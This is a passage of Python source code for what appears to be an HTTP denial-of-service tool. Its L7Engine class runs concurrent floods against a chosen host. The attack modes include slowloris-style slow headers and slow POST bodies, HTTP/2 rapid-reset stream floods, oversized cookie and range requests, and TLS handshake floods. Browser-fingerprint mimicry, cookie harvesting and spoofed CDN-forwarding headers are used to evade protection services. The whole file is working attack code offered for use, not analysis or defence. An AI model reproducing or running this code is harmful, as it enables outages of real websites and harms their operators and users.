            ("Sec-Fetch-Dest", "document"),
            ("Sec-Fetch-Mode", "navigate"),
            ("Sec-Fetch-Site", rnd.choice(("none", "same-origin", "cross-site"))),
            ("Sec-Fetch-User", "?1"),
            ("Referer", rnd.choice(REFERERS)),
            ("Connection", "keep-alive"),
        ]
    else:
        hdrs += [
            ("Host", cfg["host_header"]),
            ("Connection", "keep-alive"),
            ("sec-ch-ua", rnd.choice(SEC_CH_UA)),
            ("sec-ch-ua-mobile", "?0"),
            ("sec-ch-ua-platform", rnd.choice(('"Windows"', '"macOS"', '"Linux"'))),
            ("Upgrade-Insecure-Requests", "1"),
            ("User-Agent", rnd.choice(CHROME_UAS if profile != "raw" else USER_AGENTS)),
            ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"),
            ("Sec-Fetch-Site", rnd.choice(("none", "same-origin", "cross-site"))),
            ("Sec-Fetch-Mode", "navigate"),
            ("Sec-Fetch-User", "?1"),
            ("Sec-Fetch-Dest", "document"),
            ("Referer", rnd.choice(REFERERS)),
            ("Accept-Encoding", "gzip, deflate, br, zstd"),
            ("Accept-Language", rnd.choice(LANGS)),
        ]
    if jar:
        hdrs.append(("Cookie", _cookie_header(jar)))
    if cfg.get("method") == "httpsbypass":
        hdrs += [
            ("X-Forwarded-For", rand_ip(rnd)),
            ("X-Real-IP", rand_ip(rnd)),
            ("CF-Connecting-IP", rand_ip(rnd)),
            ("True-Client-IP", rand_ip(rnd)),
            ("X-Forwarded-Proto", "https"),
            ("Cache-Control", rnd.choice(("no-cache", "max-age=0", "no-store"))),
        ]
    if profile == "raw" or cfg.get("method") == "httpsbypass":
        rnd.shuffle(hdrs)
    if method == "POST":
        body = os.urandom(rnd.randint(32, 512))
        hdrs += [("Content-Type", "application/x-www-form-urlencoded"),
                 ("Content-Length", str(len(body)))]
    head = ("%s %s HTTP/1.1\r\n" % (method, path)) + "".join("%s: %s\r\n" % kv for kv in hdrs) + "\r\n"
    return head.encode() + body


def build_h2_headers(cfg, rnd=random, profile="chrome", jar=None):
    """Header list for an HTTP/2 HEADERS frame (lowercase names, pseudo first)."""
    jar = jar if jar is not None else {}
    path = _profile_path(cfg, rnd)
    scheme = "https" if cfg.get("tls") else "http"
    hs = [
        (":method", "GET"),
        (":authority", cfg["host_header"]),
        (":scheme", scheme),
        (":path", path),
    ]
    if profile == "firefox":
        hs += [
            ("user-agent", rnd.choice(FIREFOX_UAS)),
            ("accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
            ("accept-language", rnd.choice(LANGS)),
            ("accept-encoding", "gzip, deflate, br"),
            ("dnt", "1"),
            ("upgrade-insecure-requests", "1"),
            ("sec-fetch-dest", "document"),
            ("sec-fetch-mode", "navigate"),
            ("sec-fetch-site", rnd.choice(("none", "same-origin", "cross-site"))),
            ("sec-fetch-user", "?1"),
            ("referer", rnd.choice(REFERERS)),
        ]
    else:
        hs += [
            ("sec-ch-ua", rnd.choice(SEC_CH_UA)),
            ("sec-ch-ua-mobile", "?0"),
            ("sec-ch-ua-platform", rnd.choice(('"Windows"', '"macOS"', '"Linux"'))),
            ("upgrade-insecure-requests", "1"),
            ("user-agent", rnd.choice(CHROME_UAS)),
            ("accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"),
            ("sec-fetch-site", rnd.choice(("none", "same-origin", "cross-site"))),
            ("sec-fetch-mode", "navigate"),
            ("sec-fetch-user", "?1"),
            ("sec-fetch-dest", "document"),
            ("referer", rnd.choice(REFERERS)),
            ("accept-encoding", "gzip, deflate, br"),
            ("accept-language", rnd.choice(LANGS)),
        ]
    if cfg.get("method") == "httpsbypass":
        hs += [("x-forwarded-for", rand_ip(rnd)), ("cf-connecting-ip", rand_ip(rnd)),
               ("x-real-ip", rand_ip(rnd)), ("true-client-ip", rand_ip(rnd))]
    if jar:
        hs.append(("cookie", _cookie_header(jar)))
    return hs


def _harvest_cookies(data: bytes, jar: dict):
    for line in data.split(b"\r\n"):
        if line[:11].lower() == b"set-cookie:":
            kv = line.split(b":", 1)[1].strip().split(b";", 1)[0]
            if b"=" in kv:
                k, v = kv.split(b"=", 1)
                try:
                    jar[k.decode("latin1").strip()] = v.decode("latin1").strip()
                except Exception:
                    pass


def _harvest_h2_cookies(hdrs, jar: dict):
    for k, v in hdrs or ():
        try:
            ks = k.decode("latin1") if isinstance(k, bytes) else str(k)
            vs = v.decode("latin1") if isinstance(v, bytes) else str(v)
        except Exception:
            continue
        if ks.lower() == "set-cookie":
            kv = vs.split(";", 1)[0]
            if "=" in kv:
                name, val = kv.split("=", 1)
                jar[name.strip()] = val.strip()


def _alpn(writer):
    try:
        obj = writer.get_extra_info("ssl_object")
        return obj.selected_alpn_protocol() if obj is not None else None
    except Exception:
        return None


def _have_h2():
    try:
        import h2.connection  # noqa: F401
        return True
    except ImportError:
        return False


def build_request(cfg, rnd=random) -> bytes:
    m = cfg["method"]
    path = cfg["path"]
    if m == "random":
        path = "/" + "/".join(_word(rnd) for _ in range(rnd.randint(1, 3)))
    path += ("&" if "?" in path else "?") + "_=%08x" % rnd.getrandbits(32)

    verb = "POST" if m in ("post", "multipart") else ("PUT" if m == "put" else
                                                      ("HEAD" if m == "head" else "GET"))
    if m == "random":
        verb = rnd.choice(VERBS)

    hdrs = [
        "Host: " + cfg["host_header"],
        "User-Agent: " + rnd.choice(USER_AGENTS),
        "Accept: " + rnd.choice(ACCEPTS),
        "Accept-Language: " + rnd.choice(LANGS),
        "Accept-Encoding: gzip, deflate, br",
        "Connection: keep-alive",
        "Cache-Control: no-cache, no-store, max-age=0",
        "Pragma: no-cache",
        "X-Forwarded-For: " + rand_ip(rnd),
        "X-Real-IP: " + rand_ip(rnd),
        "Referer: %s://%s/" % ("https" if cfg["tls"] else "http", cfg["host_header"]),
    ]
    body = b""

    if m in ("post", "put", "random"):
        body = os.urandom(cfg["post_size"])
        hdrs.append("Content-Type: application/octet-stream")
        hdrs.append("Content-Length: %d" % len(body))
    elif m == "range":
        hdrs.append("Range: bytes=0-%d" % (1 << 30))
    elif m == "cookie":
        jar = "; ".join("%s=%s" % (_word(rnd), "".join(rnd.choice(ALNUM) for _ in range(64)))
                        for _ in range(48))
        hdrs.append("Cookie: " + jar)
    elif m == "multipart":
        boundary = "----" + _word(rnd, 16, 16)
        part = os.urandom(8192)
        body = (("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                 "Content-Type: application/octet-stream\r\n\r\n") % (boundary, _word(rnd), _word(rnd))
                ).encode() + part + ("\r\n--%s--\r\n" % boundary).encode()
        hdrs.append("Content-Type: multipart/form-data; boundary=" + boundary)
        hdrs.append("Content-Length: %d" % len(body))

    rnd.shuffle(hdrs)
    head = ("%s %s HTTP/1.1\r\n" % (verb, path)) + "\r\n".join(hdrs) + "\r\n\r\n"
    return head.encode() + body


def make_ssl(cfg):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ciphers = (FIREFOX_CIPHERS if cfg["method"] == "http-emulate" else
               "ECDHE+AESGCM:ECDHE+CHACHA20:DHE+AESGCM:!aNULL:!MD5:!DSS")
    try:
        ctx.set_ciphers(ciphers)
    except ssl.SSLError:
        pass
    try:
        ctx.set_alpn_protocols(["h2", "http/1.1"] if cfg["method"] in H2_METHODS else ["http/1.1"])
    except NotImplementedError:
        pass
    return ctx


async def _slow_headers(reader, writer, cfg, rnd):
    writer.write(("GET %s HTTP/1.1\r\nHost: %s\r\n" % (cfg["path"], cfg["host_header"])).encode())
    writer.write(b"User-Agent: " + rnd.choice(USER_AGENTS).encode() + b"\r\n")
    await writer.drain()
    i = 0
    while True:
        await asyncio.sleep(cfg["interval"])
        writer.write(("X-Pad-%d: %s\r\n" % (i, _word(rnd, 4, 32))).encode())
        await writer.drain()
        i += 1


async def _slow_body(reader, writer, cfg, rnd):
    total = 1 << 20
    head = ("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/octet-stream\r\n"
            "Content-Length: %d\r\n\r\n" % (cfg["path"], cfg["host_header"], total))
    writer.write(head.encode())
    await writer.drain()
    while True:
        await asyncio.sleep(cfg["interval"])
        writer.write(b"x")
        await writer.drain()


async def _h2_rapid(reader, writer, cfg, stats, rnd):
    try:
        import h2.config
        import h2.connection
    except ImportError:
        stats["err"] += 1
        return
    conn = h2.connection.H2Connection(
        config=h2.config.H2Configuration(client_side=True, header_encoding="utf-8"))
    conn.initiate_connection()
    writer.write(conn.data_to_send())
    await writer.drain()
    sid = 1
    for _ in range(cfg["streams"]):
        try:
            conn.send_headers(sid, [
                (":method", "GET"), (":path", cfg["path"]),
                (":scheme", "https"), (":authority", cfg["host_header"]),
                ("user-agent", rnd.choice(USER_AGENTS)),
            ], end_stream=True)
            writer.write(conn.data_to_send())
            conn.reset_stream(sid)
            writer.write(conn.data_to_send())
            await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
            stats["sent"] += 1
            sid += 2
            try:
                data = await asyncio.wait_for(reader.read(65536), timeout=0.001)
                if data:
                    conn.receive_data(data)
            except asyncio.TimeoutError:
                pass
        except Exception:
            break


async def _h2_profile(reader, writer, cfg, stats, rnd, profile, jar):
    """HTTP/2 request stream flood with browser headers + persisted cookies."""
    try:
        import h2.config
        import h2.connection
    except ImportError:
        return False
    try:
        conn = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=True, header_encoding="utf-8"))
        conn.initiate_connection()
        writer.write(conn.data_to_send())
        await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
    except Exception:
        return False
    sid = 1
    limit = cfg.get("streams") or 200
    rapid = cfg.get("method") == "http-cf"
    for n in range(limit):
        try:
            conn.send_headers(sid, build_h2_headers(cfg, rnd, profile, jar), end_stream=True)
            writer.write(conn.data_to_send())
            await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
            stats["sent"] += 1
            if rapid:
                conn.reset_stream(sid)
                writer.write(conn.data_to_send())
                await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
            if n % 8 == 0:
                try:
                    data = await asyncio.wait_for(reader.read(16384), timeout=0.02)
                    if data:
                        conn.receive_data(data)
                        for ev in conn.events():
                            hdrs = getattr(ev, "headers", None)
                            if hdrs:
                                _harvest_h2_cookies(hdrs, jar)
                except asyncio.TimeoutError:
                    pass
                except Exception:
                    pass
            sid += 2
        except Exception:
            break
    return True


class L7Engine:
    def __init__(self, cfg):
        self.cfg = cfg
        self.stats = {"sent": 0, "err": 0, "held": 0, "conns": 0}
        self._stop = threading.Event()
        self._paused = False
        self._thread = None
        self.t0 = None
        self._cookies = {}

    # -- lifecycle ---------------------------------------------------------
    def start(self):
        self.t0 = time.time()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def _run(self):
        try:
            asyncio.run(self._main())
        except Exception:
            pass

    async def _main(self):
        loop = asyncio.get_running_loop()
        loop.set_exception_handler(self._quiet)
        tasks = [asyncio.create_task(self._client(i)) for i in range(self.cfg["concurrency"])]
        while not self._stop.is_set():
            await asyncio.sleep(0.1)
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)

    @staticmethod
    def _quiet(loop, context):
        exc = context.get("exception")
        if isinstance(exc, (ConnectionResetError, ConnectionAbortedError, BrokenPipeError)):
            return
        if "connection_lost" in str(context.get("handle", "")):
            return
        loop.default_exception_handler(context)

    def toggle_pause(self):
        self._paused = not self._paused
        return self._paused

    def reset(self):
        for k in self.stats:
            self.stats[k] = 0
        self.t0 = time.time()

    def snapshot(self):
        return {"sent": self.stats["sent"], "errors": self.stats["err"],
                "held": self.stats["held"], "conns": self.stats["conns"],
                "workers": self.cfg["concurrency"],
                "alive": 0 if self._stop.is_set() else self.cfg["concurrency"],
                "paused": self._paused,
                "elapsed": time.time() - (self.t0 or time.time())}

    def stop(self):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=5)

    # -- clients -----------------------------------------------------------
    async def _client(self, idx):
        cfg = self.cfg
        rnd = random.Random(idx ^ int(time.time() * 1000))
        ctx = make_ssl(cfg) if cfg["tls"] else None
        while not self._stop.is_set():
            if self._paused:
                await asyncio.sleep(0.1)
                continue
            writer = None
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(cfg["host"], cfg["port"], ssl=ctx,
                                            server_hostname=cfg["host"] if ctx else None),
                    timeout=cfg["timeout"])
                self.stats["conns"] += 1
                m = cfg["method"]

                if m == "tlshand":
                    self.stats["sent"] += 1
                elif m == "slow":
                    self.stats["sent"] += 1
                    self.stats["held"] += 1
                    try:
                        await _slow_headers(reader, writer, cfg, rnd)
                    finally:
                        self.stats["held"] -= 1
                elif m == "slowpost":
                    self.stats["sent"] += 1
                    self.stats["held"] += 1
                    try:
                        await _slow_body(reader, writer, cfg, rnd)
                    finally:
                        self.stats["held"] -= 1
                elif m == "h2rapid":
                    await _h2_rapid(reader, writer, cfg, self.stats, rnd)
                elif m in PROFILE_METHODS:
                    jar = self._cookies.setdefault(idx, {})
                    if not jar:
                        jar["_ga"] = "GA1.2.%d.%d" % (rnd.getrandbits(31), int(time.time()))
                    profile = _profile_name(m)
                    if m == "http-raw":
                        profile = rnd.choice(("chrome", "firefox"))
                    if cfg["tls"] and _alpn(writer) == "h2" and _have_h2():
                        ok = await _h2_profile(reader, writer, cfg, self.stats, rnd, profile, jar)
                        if not ok:
                            self.stats["err"] += 1
                    else:
                        for n in range(cfg["pipeline"]):
                            writer.write(build_profile_request(cfg, rnd, profile, jar))
                            await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
                            self.stats["sent"] += 1
                            want = cfg["read"] or (n == 0 and m in ("browser", "http-emulate", "http-cf", "tls"))
                            if want:
                                try:
                                    data = await asyncio.wait_for(
                                        reader.read(cfg["read"] or 8192),
                                        timeout=cfg["timeout"] if cfg["read"] else 0.6)
                                    if data:
                                        _harvest_cookies(data, jar)
                                except asyncio.TimeoutError:
                                    pass
                else:
                    for _ in range(cfg["pipeline"]):
                        writer.write(build_request(cfg, rnd))
                        await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
                        self.stats["sent"] += 1
                        if cfg["read"]:
                            try:
                                await asyncio.wait_for(reader.read(cfg["read"]),
                                                       timeout=cfg["timeout"])
                            except asyncio.TimeoutError:
                                pass
            except (asyncio.TimeoutError, OSError, ssl.SSLError):
                self.stats["err"] += 1
            except asyncio.CancelledError:
                raise
            finally:
                self.stats["conns"] = max(0, self.stats["conns"] - 1)
                if writer is not None:
                    try:
                        writer.transport.abort()
                    except Exception:
                        pass
